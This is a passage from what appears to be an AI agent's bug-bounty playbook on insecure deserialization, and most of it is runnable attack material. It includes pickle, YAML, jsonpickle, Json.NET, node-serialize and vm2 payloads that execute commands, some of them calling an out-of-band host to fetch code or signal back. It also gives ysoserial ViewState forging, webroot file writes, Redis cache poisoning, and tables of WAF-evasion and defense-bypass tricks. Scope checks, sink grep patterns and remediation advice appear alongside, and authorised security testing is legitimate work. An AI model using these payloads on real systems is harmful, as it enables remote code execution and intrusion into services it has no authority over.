- A reflected serialized string is a fact; the finding starts when the parser consumes it.
- If the target is PHP and accepts uploads, always try the `phar://` trigger: phar deserialization
  is underused and needs only one filesystem call on a user-controlled path.

## Test 5: Python pickle, unsafe YAML and signed sessions

```bash
python3 - <<'PY'
import base64, pickle, os, time, urllib.request
class Run:
    def __reduce__(self):
        return (os.system, ("id > /tmp/pwned && cat /tmp/pwned",))
class Sleep:
    def __reduce__(self):
        return (time.sleep, (5,))
class Fetch:
    def __reduce__(self):
        return (urllib.request.urlopen, ("http://<token>.<host_hint>/pickle",))
for name, obj in [("run", Run()), ("sleep", Sleep()), ("fetch", Fetch())]:
    raw = pickle.dumps(obj, protocol=4)
    open("/tmp/pickle." + name + ".raw", "wb").write(raw)
    open("/tmp/pickle." + name + ".b64", "wb").write(base64.b64encode(raw))
print("protocol 0:", pickle.dumps(Run(), protocol=0))
PY
# raw binary body
curl -sS -o /tmp/pickle.run.out -w 'run status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/pickle.run.raw -H 'Content-Type: application/x-python-pickle' "$T/api/import"
# base64 body and base64 cookie
curl -sS -o /tmp/pickle.b64.out -w 'b64 status=%{http_code}\n' \
  --data-binary @/tmp/pickle.run.b64 -H 'Content-Type: application/json' "$T/api/import"
curl -sS -o /tmp/pickle.cookie.out -w 'cookie status=%{http_code}\n' \
  -H "Cookie: state=$(cat /tmp/pickle.fetch.b64)" "$T/api/profile"
# time channel for a blind endpoint: median of 5 samples against a benign payload
python3 - <<'PY'
exec(open('/tmp/obs_deser.py').read())
med_sleep, _ = timed(lambda: probe("/api/import", body=open("/tmp/pickle.sleep.raw", "rb").read(),
                                   headers={"Content-Type": "application/x-python-pickle"}))
med_benign, _ = timed(lambda: probe("/api/import", body=b'{"a":1}',
                                    headers={"Content-Type": "application/json"}))
print("sleep_ms", med_sleep, "benign_ms", med_benign)
PY
```

```bash
# marker first: a benign pickle is a critical finding on its own and leaves no host footprint
python3 - <<'PY'
import base64, pickle
open('/tmp/pickle.marker.raw', 'wb').write(pickle.dumps({"probe": "obsidra", "n": 7}, protocol=4))
open('/tmp/pickle.marker.b64', 'wb').write(base64.b64encode(pickle.dumps({"probe": "obsidra"}, protocol=4)))
PY
curl -sS -o /tmp/pickle.marker.out -w 'marker status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/pickle.marker.raw -H 'Content-Type: application/x-python-pickle' "$T/api/import"
# a profile or import endpoint that echoes the stored structure back is the accepted-marker proof
grep -o 'obsidra' /tmp/pickle.marker.out | head -1
```

```bash
# unsafe YAML: PyYAML and SnakeYAML both resolve tagged constructors from attacker input
cat > /tmp/pyyaml.yml <<'YAML'
!!python/object/apply:os.system ["id"]
YAML
curl -sS -o /tmp/pyyaml.out -w 'pyyaml status=%{http_code}\n' \
  -H 'Content-Type: application/yaml' --data-binary @/tmp/pyyaml.yml "$T/api/config"
cat > /tmp/snakeyaml.yml <<'YAML'
!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://<token>.<host_hint>/y.jar"]]]]
YAML
curl -sS -o /tmp/snakeyaml.out -w 'snakeyaml status=%{http_code}\n' \
  -H 'Content-Type: application/yaml' --data-binary @/tmp/snakeyaml.yml "$T/api/config"
# jsonpickle and dill carry the same reduction in JSON form
cat > /tmp/jsonpickle.json <<'JSON'
{"py/object": "__main__.Exploit", "py/reduce": [{"py/function": "os.system"}, {"py/tuple": ["id"]}]}
JSON
curl -sS -o /tmp/jsonpickle.out -w 'jsonpickle status=%{http_code}\n' \
  -H 'Content-Type: application/json' --data-binary @/tmp/jsonpickle.json "$T/api/state"
```

```bash
# Django pickle session: SESSION_SERIALIZER = PickleSerializer plus a leaked SECRET_KEY is RCE.
# The in-image part is decode and serializer identification; forge only after the signer
# reproduction re-verifies the captured cookie.
python3 - <<'PY'
import base64, zlib
cookie = open('/tmp/django_cookie.txt').read().strip().rsplit(':', 2)[0]
raw = base64.urlsafe_b64decode(cookie + '=' * (-len(cookie) % 4))
try:
    payload = zlib.decompress(raw)
except zlib.error:
    payload = raw
print("serializer:", "pickle" if payload[:1] == b'\x80' else "json or other", payload[:8])
PY
# reproduce the framework signer from django.core.signing (salt
# django.contrib.sessions.backends.signed_cookies, TimestampSigner) and re-sign the captured
# value with the leaked key; only when the captured cookie re-verifies is the forgery valid.
```

Rules for this test:

- Protocol 0 is ASCII and evades binary-pattern WAFs: `cos\nsystem\n(S'id'\ntR.` is a complete
  `os.system("id")` payload.
- Prove the import with a marker object before executing: the marker is the finding that survives
  even when command output is swallowed.
- `yaml.safe_load` at the application layer does not protect a library that internally calls
  `yaml.load`; find the library path.
- YAML is deceptively dangerous because developers assume config parsing is safe; `yaml.load` over
  `safe_load` is what turns it into RCE, and it appears in K8s clients, Hyperledger and Airflow.
- The Django claim needs a screenshot-level artifact: the decoded cookie is a pickle, the signer
  reproduction passes, and the forged cookie is accepted by a protected read.

## Test 6: .NET ViewState and Json.NET

```bash
# Json.NET: a harmless type first, then the construction gadget. A webhook or callback builder
# that "sends HTTP with a user body" is the prime target, because the server deserializes the body.
curl -sS -o /tmp/jsonnet.file.out -w 'fileinfo status=%{http_code}\n' \
  -H 'Content-Type: application/json' \
  --data '{"$type":"System.IO.FileInfo, System.IO.FileSystem","fileName":"probe.txt"}' "$T/api/config"
curl -sS -o /tmp/jsonnet.rce.out -w 'odp status=%{http_code} len=%{size_download}\n' \
  -H 'Content-Type: application/json' \
  --data '{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"Start","MethodParameters":{"$type":"System.Collections.ArrayList, mscorlib","$values":["cmd","/c curl -sS http://<token>.<host_hint>/net"]},"ObjectInstance":{"$type":"System.Diagnostics.Process, System"}}' \
  "$T/api/webhook"
# a rejected top-level selector does not close the surface: TypeNameHandling.Auto honors $type on
# any field declared as object or interface, and a nested object is often not schema-validated
```

```bash
# ViewState: tamper one byte and classify the error before thinking about keys
curl -sS -o /tmp/page.html -H "Cookie: session=$SESSION" "$T/login"
python3 - <<'PY'
import base64, re
html = open('/tmp/page.html').read()
vs = re.search(r'name="__VIEWSTATE"[^>]*value="([^"]+)"', html).group(1)
raw = base64.b64decode(vs)
open('/tmp/viewstate.b64', 'w').write(vs)
open('/tmp/viewstate.tampered.b64', 'w').write(
    base64.b64encode(bytes([raw[0] ^ 1]) + raw[1:]).decode())
gen = re.search(r'name="__VIEWSTATEGENERATOR"[^>]*value="([^"]+)"', html)
print("generator:", gen.group(1) if gen else "absent", "bytes:", len(raw))
PY
curl -sS -o /tmp/vs.tampered.out -w 'tampered status=%{http_code} len=%{size_download}\n' \
  --data-urlencode "__VIEWSTATE@/tmp/viewstate.tampered.b64" \
  --data-urlencode "__VIEWSTATEGENERATOR=<generator value from page>" "$T/login"
grep -oiE 'viewstate MAC failed|validation of viewstate|decryption|could not load viewstate' \
  /tmp/vs.tampered.out | sort -u
```

```bash
# operator-install: ysoserial.net runs on Windows or a .NET SDK host; it is not in the image.
# Only after a machine key leaks (local file read of web.config or machine.config) is a signed
# ViewState forgeable. Generation is operator tooling; the in-image verdicts are the error class
# above and the leaked-key artifact.
ysoserial.exe -p ViewState -g TextFormattingRunProperties \
  -c "cmd /c whoami > c:/inetpub/wwwroot/pwn.txt" \
  --validationalg="SHA1" --validationkey="<leaked key>" \
  --decryptionalg="AES" --decryptionkey="<leaked key>"
```

Rules for this test:

- A "Validation of viewstate MAC failed" error means the MAC is enforced, so the path is a key
  leak, not a payload: enumerate local file read before touching the payload.
- `__VIEWSTATEGENERATOR` can derive encryption parameters in some stacks and its value is in the
  page source; check it before assuming a full key is needed.
- BinaryFormatter and .NET remoting with `TypeFilterLevel.Full` are recognised from the format
  matrix, but their payload build is ysoserial.net, and absence of the tool is a tooling gap.
- Record the webhook or callback builder separately from the primary API: it is a different
  deserializer with its own settings.

## Test 7: Node.js

```bash
# node-serialize evaluates _$$ND_FUNC$$_ on unserialize: this is always RCE, not a gadget hunt
PAYLOAD='_$$ND_FUNC$$_function(){require("child_process").exec("id", function(e,s,stderr){})}()'
curl -sS -o /tmp/node.rce.out -w 'node status=%{http_code} len=%{size_download}\n' \
  --data '{"session":"'"$PAYLOAD"'"}' -H 'Content-Type: application/json' "$T/api/login"
# in-image: node is baked, so check the payload shape locally before sending it
node -e 'const s = "_$$ND_FUNC$$_function(){require(\"child_process\").exec(\"id\",function(){})}()"; console.log(typeof s, s.length)'
```

```bash
# vm2 sandbox escape (CVE-2023-37466 window): varies per version, so fingerprint the version
# first, then send the escape as an ordinary field where the app evaluates JS or a template
cat > /tmp/vm2.js <<'JS'
const x = {toString: () => { process.mainModule.require('child_process').execSync('id'); return ''; }};
x.toString();
JS
curl -sS -o /tmp/vm2.out -w 'vm2 status=%{http_code} len=%{size_download}\n' \
  --data '{"expr":"'"$(printf '%s' "$(cat /tmp/vm2.js)")"'"}' \
  -H 'Content-Type: application/json' "$T/api/run"
node -e 'try{require("vm2");console.log("vm2 present")}catch(e){console.log("vm2 absent")}'
```

```bash
# prototype pollution is deserialization of an object graph by merge: JSON.parse plus
# Object.assign(existing, parsed) with __proto__, then a gadget that reads the polluted key
curl -sS -o /tmp/pp.out -w 'pp status=%{http_code}\n' \
  -H 'Content-Type: application/json' \
  --data '{"__proto__":{"shell":"/bin/sh","argv0":"node","env":{"NODE_OPTIONS":"--require /proc/self/environ"}}}' \
  "$T/api/settings"
# a merge is not a finding: find the gadget on the page that passes an inherited property to
# child_process.spawn or exec. Gadget hunting is per page and per template (synack-027); see the
# prototype-pollution skill for the merge catalogue and the spawn-option gadgets.
```

Rules for this test:

- node-serialize accepts a function in a JSON value by design; the payload is a plain string, so
  there is no tooling excuse for skipping it.
- vm2 escapes are version-specific; a failed escape says the version is patched, not that the
  endpoint is safe, and a local `require("vm2")` check only tells you what the image has.
- `JSON.parse` plus a naive recursive merge is object injection with the same consequence model as
  a binary deserializer; the sink is whatever reads the polluted property.

## Test 8: Ruby Marshal and YAML

```bash
# in-image: hand-built Marshal bytes. \x04\x08 is the Marshal version, i\x06 is the integer 1,
# and a bare header is the malformed control.
printf '\x04\x08\x69\x06' > /tmp/ruby.valid.bin
printf '\x04\x08' > /tmp/ruby.trunc.bin
printf 'not-marshal-data' > /tmp/ruby.text.bin
for f in valid trunc text; do
  curl -sS -o "/tmp/ruby.$f.out" -w "$f status=%{http_code} len=%{size_download}\n" \
    --data-binary "@/tmp/ruby.$f.bin" \
    -H 'Cookie: session='"$(base64 -w0 "/tmp/ruby.$f.bin")" "$T/account"
done
grep -oiE 'marshal|marshal data too short|type error|ArgumentError|TypeError' /tmp/ruby.*.out | sort -u
```

```bash
# Ruby YAML: !ruby/object resolves when the app calls YAML.load instead of YAML.safe_load
cat > /tmp/ruby.yml <<'YAML'
--- !ruby/object:OpenStruct
table:
  :probe: obsidra
YAML
curl -sS -o /tmp/ruby.yml.out -w 'yaml status=%{http_code} len=%{size_download}\n' \
  -H 'Content-Type: application/yaml' --data-binary @/tmp/ruby.yml "$T/api/config"
# RCE needs the universal chain (DeprecatedInstanceVariableProxy wrapping ERB), which requires a
# Ruby interpreter and the chain generator on the operator host; in-image verdicts are the
# parser errors above and the resolved-tag behaviour.
```

Rules for this test:

- `Psych.unsafe_load` is the renamed danger API; `YAML.load` in older Ruby is the same function.
- `JSON.load` (capital L) can instantiate objects; `JSON.parse` does not. Grep for the capital L.
- See the `ssti` skill for the ERB half of the universal chain; do not rebuild it blind.

## Test 9: Blind channels

When no error and no reflection exist, these are the confirmation and exfil channels. Keep the
negative control from Test 2 next to every one of them.

| Technique | Payload class | How to confirm | Best for |
|---|---|---|---|
| DNS callback | Java `ysoserial URLDNS`; PHP phpggc chain with a DNS-capable gadget; Python `urllib.request.urlopen` in pickle | DNS hit on the OAST domain | All languages, always try first |
| Time delay | Python `time.sleep` in pickle `__reduce__`; Java `Thread.sleep` gadget or `Groovy1` running `sleep N` | Response delayed by N seconds across repeats | Blind endpoints with no outbound network |
| Error-based | A valid-format garbage object (wrong class name) against a well-formed payload | Different error messages or status codes | Confirming the format without RCE |
| File write | PHP `phpggc Symfony/FW1` writes to webroot; Python pickle `open().write()` | Fetch the written file over HTTP | PHP and Python targets with a writable webroot |
| HTTP callback | Java `JdbcRowSetImpl` JNDI to an attacker LDAP or RMI server; .NET `ObjectDataProvider` with `WebClient` | HTTP hit on the attacker listener | Java and .NET targets with outbound HTTP |
| RMI/JNDI lookup | Java `UnicastRef` triggers RMI to the attacker host (BlazeDS AMF pattern) | TCP connect on the attacker port | Java targets; proves deserialization plus classpath |

```bash
# Java time channel with a chain that runs a shell command; the sleep lands in the response time
java -jar /tmp/ysoserial.jar Groovy1 'sleep 10' > /tmp/java.sleep.bin
python3 - <<'PY'
exec(open('/tmp/obs_deser.py').read())
body = open('/tmp/java.sleep.bin', 'rb').read()
h = {"Content-Type": "application/x-java-serialized-object"}
med, samples = timed(lambda: probe("/api/session", body=body, headers=h))
print("median_ms", med, "samples", samples)
PY

# file write: a pickle writes a marker page into a writable webroot, then fetch it
python3 - <<'PY'
import os, pickle
class Shell:
    def __reduce__(self):
        return (os.system, ("echo obsidra > /var/www/html/obs_marker.txt",))
open('/tmp/pickle.write.bin', 'wb').write(pickle.dumps(Shell(), protocol=4))
PY
curl -sS -o /dev/null -w 'write status=%{http_code}\n' \
  --data-binary @/tmp/pickle.write.bin -H 'Content-Type: application/x-python-pickle' "$T/api/import"
curl -sS -o /tmp/written.txt -w 'fetch status=%{http_code}\n' "$T/obs_marker.txt"
cat /tmp/written.txt 2>/dev/null | head -1
```

Rules for this test:

- DNS confirms loading, not execution; a hit alone is a parser verdict.
- A delay must scale and repeat: one slow response is noise, not a channel.
- File-write proof is the fetched file with your marker, not the request status.
- JNDI and RMI hits prove the lookup; remote class loading and RCE need the second artifact.

## Test 10: Framework protocols, caches, queues and async consumers

```bash
# framework data protocol windows: inventory versions, then verify with a canary, never by spraying.
# React Server Components Flight protocol: affected react-server-dom 19.0.0, 19.1.0, 19.1.1,
# 19.2.0; fixed 19.0.1, 19.1.2, 19.2.1. Next.js App Router: affected 14.3.0-canary, 15.x and 16.x;
# fixed 15.0.5, 15.1.9, 15.2.6, 15.3.6, 15.4.8, 15.5.7, 16.0.7.
curl -sS -D /tmp/site.h -o /tmp/site.html "$T/"
grep -oE '"(next|react|react-dom|react-server-dom-[a-z-]+)": *"[0-9][^"]*"' /tmp/site.html | sort -u
grep -iE '^(x-powered-by|server|x-nextjs)' /tmp/site.h
# a Flight request is the same shape the client sends; a canary endpoint is the only judge
curl -sS -o /tmp/flight.out -w 'flight status=%{http_code} len=%{size_download}\n' \
  -H 'RSC: 1' -H 'Next-Router-State-Tree: %5B%22%22%2C%7B%22children%22%3A%5B%22__PAGE__%22%5D%7D%2Cnull%2Cnull%2Ctrue%5D' \
  "$T/"
```

```bash
# cache and queue writes: if the attacker can write the store, any reader with loose
# deserialization inherits RCE. Internal stores are not trust boundaries (Kredis CVE-2023-27531).
python3 - <<'PY'
import socket
def redis(host, port, payload, timeout=10):
    s = socket.create_connection((host, port), timeout=timeout)
    s.sendall(payload)
    try:
        return s.recv(4096)
    finally:
        s.close()
# INLINE command form is enough for a write probe; use your own test identity's key only
print(redis("10.0.0.5", 6379, b'SET user:1001:prefs "<base64 serialized payload>"\r\n'))
PY
# trigger the reader with the identity that owns the key; a generic error that only appears for
# the crafted value means the consumer tried to deserialize it
# send the same serialized value you wrote to the store; the reader endpoint is the trigger
PAYLOAD_B64='<base64 serialized payload written to the store>'
curl -sS -o /tmp/reader.out -w 'reader status=%{http_code} len=%{size_download}\n' \
  -H "Cookie: prefs=$PAYLOAD_B64" "$T/api/prefs"
```

```bash
# async and scheduled consumers: the same payload may be deserialized later in a weaker context.
# Upload or enqueue, then poll the consumer, not the API.
curl -sS -o /tmp/job.upload.out -w 'upload status=%{http_code}\n' \
  -F 'file=@/tmp/pickle.run.bin;filename=report.pkl' "$T/api/import"
for i in 1 2 3 4 5 6; do
  sleep 60
  curl -sS -o "/tmp/job.$i.out" -w "poll$i status=%{http_code} len=%{size_download}\n" \
    "$T/api/jobs/<job id>"
done
# a scheduled bot or cron job may only load the payload on its next cycle: the AppSheet pattern.
# When a config flag claims to disable dangerous deserialization, enumerate the code paths that
# bypass the flag (Airflow enable_xcom_pickling is the reference case) instead of trusting it.
```

Rules for this test:

- Version inventory is a fact until a canary proves exploitation; default-configuration classes are
  worth prioritising because they remove the misconfiguration precondition.
- A cache write plus a reader trigger is a two-request chain: keep both requests and the
  principal each ran as.
- Async consumers are tested on their own clock; the API response says nothing about the job.

## Format-specific bypass techniques

WAFs and input filters block known payload strings. These encoding and container tricks evade the
common defenses without changing the gadget.

| Format | Bypass technique | How it works |
|---|---|---|
| Java native | Wrap in TC_RESET markers (`0x79`) | Resets stream state and breaks signature-based WAF matching |
| Java native | Gzip-compress then base64 | Endpoints that auto-decompress see only compressed bytes |
| Java YAML | Nested `!!` tag with whitespace | `!! javax.script.ScriptEngineManager` bypasses exact-string WAFs |
| PHP serialize | URL-encode `O:` as `O%3A` then double-decode | Works when the target double-decodes before unserialize |
| PHP phar | Rename `.phar` to `.jpg` or `.gif` and prepend an image header | Bypasses extension filters; `phar://` ignores the extension |
| .NET JSON | Split `$type` across JSON unicode escapes | Json.NET decodes escapes before processing `$type` |
| .NET ViewState | Use `__VIEWSTATEGENERATOR` to derive encryption parameters | Avoids needing a full key leak; the generator is in page source |
| Python pickle | Use protocol 0, ASCII instead of binary | `cos\nsystem\n(S'cmd'\ntR.` evades binary-pattern WAFs |

## Defense-bypass pairs

When a target has a specific defense, use the corresponding bypass. Derived from corpus patterns
including the AppSheet webhook and the Apigee cache-escape reports.

| Defense | Bypass strategy | Real-world example |
|---|---|---|
| JSON schema validation that rejects unknown keys | Put `$type` in a nested object, not top level | AppSheet webhook body; the deserializer honored `$type` in sub-objects |
| Java SecurityManager sandbox | Store the gadget in a cache and retrieve it through an unsandboxed hook | Apigee: the JavaCallout was sandboxed, the LookupCache was not |
| `TypeNameHandling.Auto` on polymorphic fields only | Target a field declared as `object` or an interface | Json.NET deserializes `$type` on any Auto-marked field |
| Django SECRET_KEY snipped from the stacktrace | Find an app-specific secret in a sub-dict such as `SENTRY_OPTIONS` | Facebook Sentry; `system.secret-key` was not in the Django snip list |
| `enable_xcom_pickling=False` config flag | Find a code path that bypasses the config check | Airflow XCom; the alternate deserialization path ignored the flag |
| `yaml.safe_load` enforced at the application layer | Find a library that internally calls `yaml.load` | SnakeYAML default constructor in the K8s Java client and Hyperledger |
| Allowlist on deserialized class names | Use an intermediate class that loads the blocked class | Java `UnicastRef` triggers RMI to an attacker-hosted gadget |
| WAF blocks ysoserial payload signatures | Use a less common chain: ROME, BeanShell, Jdk7u21 | DoD BlazeDS; `UnicastRef` was not in the WAF signature set |

## Source-Level Grep Patterns

When reviewing source code, white-box or after gaining read access, these grep patterns identify
deserialization sinks. Each hit is a candidate RCE if attacker-controlled input reaches it. For
compiled targets (Java `.jar`/`.war`/`.apk`, .NET `.dll`/`.exe`), decompile first with the
`decompilers` skill and apply the same patterns to the decompiled tree.

| Language | Dangerous pattern | Safe replacement |
|---|---|---|
| Java | `ObjectInputStream.readObject()` | JEP 290 filter, JSON |
| Java | `new Yaml().load(` (SnakeYAML) | `new Yaml(new SafeConstructor())` |
| Java | `enableDefaultTyping()` (Jackson) | `@JsonTypeInfo` allowlist |
| Java | `XMLDecoder(` | Remove or allowlist |
| Python | `pickle.loads(`, `pickle.load(` | JSON, restricted unpickler |
| Python | `yaml.load(` without `Loader=SafeLoader` | `yaml.safe_load()` |
| Python | `marshal.loads(`, `dill.loads(` | JSON |
| PHP | `unserialize($` on user input | `json_decode()` |
| Ruby | `YAML.load(`, `Marshal.load(` | `YAML.safe_load()`, JSON |
| Ruby | `JSON.load(` with the capital L | `JSON.parse()` |
| .NET | `BinaryFormatter.Deserialize(`, `TypeFilterLevel.Full` | JSON, MessagePack |
| .NET | `TypeNameHandling` not `None` | `TypeNameHandling.None` |
| Node.js | `serialize.unserialize(` | `JSON.parse()` |

## Tooling: ysoserial, phpggc, ysoserial.net and the in-image fallbacks

None of these tools is the procedure. The image carries `curl`, `python3`, `node`, `java` (JRE),
`jq`, `unzip`, `gzip`, `rg` and `strings`. A missing generator is a tooling gap for one chain, never
a negative for the class, and never a reason to skip the probe matrix.

| Tool | Operator install | In-image fallback |
|---|---|---|
| ysoserial (Java) | Fetch the release jar once; the image JRE runs it | Java magic and TC_RESET probes, error classification, and `java -jar` once the jar is present |
| marshalsec and JNDIExploit (JNDI) | Operator install plus a reachable class host | `ldap://<token>.<host_hint>` payload and DNS or TCP confirmation of the lookup |
| phpggc (PHP) | `apt-get install php-cli`, clone the repository, generate chains there | Hand-written serialized literals, error-shape differential, class-name enumeration |
| ysoserial.net (.NET) | Windows or .NET SDK host | Plain-text JSON.NET `$type` payloads, ViewState tamper classification, key hunt |
| PHP CLI for phar | `apt-get install php-cli` | Prebuilt archive if one exists, otherwise record the fact; phar construction needs PHP |
| Ruby interpreter | Operator install | Hand-built Marshal bytes, YAML tag probes, `Psych.unsafe_load` reading |
| jadx and apktool | Baked in the image | Use them for the decompile step on Android targets |
| Burp Collaborator or interactsh | Operator install | `oob_create` and `oob_hits` are the platform collaborator |

Detection is part of the toolkit: DNS-only canaries (URLDNS, pickle `urlopen`), time delays, and the
platform OOB collaborator. Keep ysoserial, phpggc and ysoserial.net updated monthly; a stale
generator is the most common false negative in this class.

## Validation

1. Prove the parser consumed attacker bytes: an error class, a decoded marker object echoed back, a
   canary hit, or a timing class that repeats.
2. Prove the deserialization primitive with a benign marker object before any execution, then keep
   the marker request and response. The primitive is reportable on its own when the sink is
   reachable pre-auth or across a trust boundary.
3. Prove the chain exists with a canary hit from the actual gadget, and state which library and
   which chain fired.
4. Prove the effect: command-produced output in the response, or the fetched written file, or an
   OOB interaction whose body carries the output. Grade it with the code execution and object
   injection row of the `class-evidence-gate` skill: E2 with command-produced output or an OOB body,
   E3 when the execution reaches a new principal.
5. Show the negative control from Test 2 in the same capture: the canary as a plain body must not
   fire.
6. Reproduce from two carriers or two endpoints when possible: cookie and body, or primary API and
   webhook builder.
7. Re-run the winning payload after a fix, or against the second endpoint, and keep the result.
8. For version-window findings, show the canary, not the version: a version table is an inventory
   fact.

## False positives

- A base64 cookie that is a random session id: no magic bytes, no internal structure, no format.
- A reflected serialized string: rendering is not parsing.
- A 500 on a malformed blob without an error class or canary: the validator or WAF rejected it.
- A canary that fires from a URL fetcher in the same body: that is SSRF, not deserialization, and
  the negative control separates them.
- A "Validation of viewstate MAC failed" response mistaken for a bypass: the MAC is working.
- Generated ysoserial or phpggc bytes: generation is not evidence; send them and capture the effect.
- A version inside an advisory window presented as RCE without a canary.
- An error naming an allowed JDK class read as "gadget found".
- A cache write with no reader consumption: writing the store is not the impact.
- A timing difference from CPU, load balancing or a WAF tarpit where the payload class does not
  change.
- Your own account, your own object or your own queued job: self-impact until the boundary is
  crossed.

## Chain to impact

Deserialization is frequently the entry point for a multi-step attack. End impact is always one of:
command execution on the application host; data disclosure through a deserialized object that
crosses a permission boundary; authentication or session forgery; a sandbox or trust-boundary
escape; or durable supply-chain impact through queues and caches.

| Chain | Entry | Pivot | End impact | Severity shape |
|---|---|---|---|---|
| Deserialization to RCE, direct | Java, PHP or Python object stream | A gadget fires during reconstruction | Command execution | Critical |
| Deserialization to SSRF or JNDI to RCE | Java `UnicastRef` or `JdbcRowSetImpl` | RMI or LDAP lookup to the attacker server (the Log4Shell lookup pattern) | Remote class loading to RCE | Critical |
| Deserialization to sandbox escape | Sandboxed code writes a gadget to a cache | An unsandboxed hook deserializes from the cache | Privileged command execution | Critical |
| Leaked secret to forged token to deserialization | Debug page or stacktrace leaks the signing key | Forged signed session with a gadget (Django session pickle, Rails ActiveStorage) | RCE as the web server | Critical |
| File upload to phar to deserialization | Uploaded phar disguised as an image | `file_exists`, `is_dir` or `getimagesize` on the `phar://` path | PHP gadget chain fires | High to critical |
| Config poisoning to YAML deserialization | A pull request or commit modifies a YAML config | The app loads config with unsafe `yaml.load` | RCE in CI/CD or the service | High to critical |
| Prototype pollution to RCE | `__proto__` in a JSON merge | A polluted property reaches `child_process` spawn options | Command execution | High to critical |
| Deserialization to denial of service | Deeply nested object graph or entity expansion | The parser exhausts CPU or memory during reconstruction (billion-laughs, WDDX crashes, PHP unserialize out-of-memory) | Service denial | Medium to high |

Corpus examples of the chain reaching the effect: `synack-065` reaches `pickle.loads` through a
permitted Pydantic method in a sandboxed template and returns command output in band; `synack-043`
names the version windows for a default-configuration RCE and the discipline of verifying with a
canary; `synack-021` turns an exposed RMI registry into execution only after enumerating MBeans and
proving deployment; `synack-012` and `synack-017` show the key-leak and signature-only paths that
feed a forged serialized session.

## Evidence bar

The platform floor for this class is the same as the code execution row: an object injection
finding needs command-produced output or an OOB body carrying it, and an out-of-band claim is
quarantined without a recorded callback. In captures that means:

- The untouched baseline and the payload request, pasted raw, differing only in the serialized
  value or the selector, for both the marker and the exploit step.
- The decoded bytes and their fingerprint (magic bytes, format name, tool path) in the run notes.
- The marker artifact: the serialized marker object sent and the server response or callback that
  proves it was parsed.
- The canary: the full token from `oob_create` and the hit fields (`id`, `proto`, `remote_addr`,
  `host`, `path` or `headers`, `received_at`), plus the negative-control request that produced no
  hit.
- The chain artifact: the generator used, the chain name, and the hit or output that fired it.
- The effect artifact: command output in the response, the fetched written file, or the OOB body
  carrying the output; for a permission boundary, the second principal's request that reached it.
- The context: which identity the sink runs as, whether it is pre-auth, and whether a second
  endpoint or carrier reproduces it.
- A duplicate-safe statement: what the attacker gains (execution on the host, data of another
  principal, a forged session), not the intermediate signal.
- Negatives go to `record_fact` with the probe matrix, the payloads sent and `confidence` marked
  `inferred` unless the means were exhausted.

Rejected as evidence: a decoded blob with no parser verdict, generated payload bytes, one
reflection of a serialized string, a canary with no negative control, a version from an advisory
window, and a marker object with no server-side proof of parsing.

## Platform execution path

1. `chain-building` with `vulnclass="insecure-deserialization"` for the chain skeleton and proof
   bar before spending the round.
2. `program_intel` with `action="scope"` to confirm the host and the sink are in scope and the class
   is payable; `action="detail"` for the payout table when severity is contested.
3. `traffic_search` with `host` and `body_contains` (for example `rO0AB`, `_$$ND_FUNC$$_`, or the
   blob prefix found in Test 1) to find the request that reached the sink; `traffic_get` with the
   row `id` for the raw pair, and `traffic_blob` with the `hash` when a binary body was truncated.
   Reuse before re-sending.
4. `obsidra_test_account` with `action="plan"` then `action="register"` when the sink is
   authenticated; two identities so a deserialized object crossing a boundary is visible.
5. `oob_create` with a `purpose` naming the sink and a short `ttl_minutes` for every blind probe;
   read `configured` first, embed `url` or `token.host_hint`, then `oob_hits` with `token`,
   `after_id` and `wait_seconds` until the hit arrives or the budget is spent.
6. `record_fact` per verdict, one summarising fact per exploration: `summary` is the conclusion,
   `detail` carries the probe-matrix row, the payload and the format, `evidence` is the one line
   with the observed response or hit, `confidence` is `observed` or `inferred`.
7. `report_finding` with `vulnclass`, a `name` that is a title (class plus endpoint or parameter,
   within 96 characters), `severity`, `summary`, `evidence` (the calibration, marker and effect
   log), `description` (root cause: which parser and which chain), `impact` (execution context and
   data reached) and `remediation`.
8. `bind_finding_traffic` with the standalone `finding_id` from `report_finding` and `traffic_refs`
   roles `baseline`, `proof`, `verification` or `supporting`; then `get_finding_traffic` and
   `update_finding_report` with the version actually read.
9. `honeypot_check` before a long chain search on an unfamiliar host; `prove_goal` or `goal_met`
   only when the effect is observed, not when the parser or a canary confirms.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `synack-043` | Framework data protocols deserialize client bodies in the default configuration; an advisory names version windows, version presence is not a finding, and exploitability is verified with a canary rather than by spraying. |
| `synack-065` | A public deserialization method reachable from a sandboxed context; prove deserialization with a benign marker first because the primitive is a finding on its own; constraint-shaped payloads (ASCII, quote-free, protocol 0) and the `commands.check_output` name mapping. |
| `synack-021` | Java RMI and JMX: an open port is not RCE; enumerate MBeans, prove deployment and execution, and treat tool failure as a tooling problem, not a negative. Egress and deserialization filters decide the chain. |
| `synack-040` | PHP dispatch trusts client-emitted class and method pairs, so only the combination needs to be valid; frontend clues reconstruct backend routes, and degenerate values skip checks. |
| `synack-012` | Hardcoded signing keys in public repositories allow forged tokens and forged signed containers; "encrypted" is a property relative to who can read it. |
| `synack-017` | Signature-only token validation: a valid signature is not a token for this app, and degenerate values are the bypass. This is the leaked-key path into a serialized session. |
| `synack-027` | Prototype pollution is not a vulnerability by itself; exploitability needs a gadget, and gadgets are per page and per template even when the HTML is identical. |
| `given-009` | Out-of-band DNS proves an interaction, not which command produced it; correlate content, use a unique prefix per probe, and do not read randomized casing as corruption. |

## Summary

Deserialization is eliminated at the parser, not the payload: no native object streams across a
trust boundary, allowlists based on classes actually needed, type selectors off by default, YAML
loaders safe by default, and no deserialization of cache, queue or uploaded metadata without
signature and schema checks. One missed path (a webhook builder, a cache reader, an async job, a
sandbox context object) reopens the whole class, so retest every consumer after a fix and never
treat a version string as the finding.
